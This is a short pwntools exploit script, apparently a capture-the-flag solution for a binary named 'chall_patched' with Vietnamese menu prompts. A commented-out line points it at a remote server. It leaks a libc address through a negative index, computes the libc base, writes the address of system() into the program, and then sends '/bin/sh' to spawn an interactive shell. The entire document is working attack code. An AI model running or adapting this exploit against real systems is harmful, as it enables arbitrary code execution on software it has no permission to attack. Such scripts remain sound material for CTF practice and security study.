from pwn import *

exe = ELF("chall_patched")
libc = ELF("./libc.so.6")
ld = ELF("./ld-linux-x86-64.so.2")

context.binary = exe

p = process('./chall_patched')
# p = remote('62.171.183.36', 30017)

p.sendlineafter(b'> ', b'2')
p.sendlineafter(b': ', b'-16')

p.recvuntil(b'gia tri: ')
leak_libc = int(p.recv(14), 16)
log.success(f'Leak Libc : {hex(leak_libc)}')
libc.address = leak_libc - 0x879d0
log.success(f'Libc Base : {hex(libc.address)}')

system = libc.symbols['system']
target = f"{system:x}"
log.success(f'System : {target}')

p.sendlineafter(b'> ', b'1')
p.sendlineafter(b': ', b'-16')
p.sendlineafter(b': ', target)

p.sendlineafter(b'> ', b'3')
p.sendlineafter(b'loi nhan: ', b'/bin/sh')

p.sendlineafter(b'> ', b'4')

# 4294967295

p.interactive()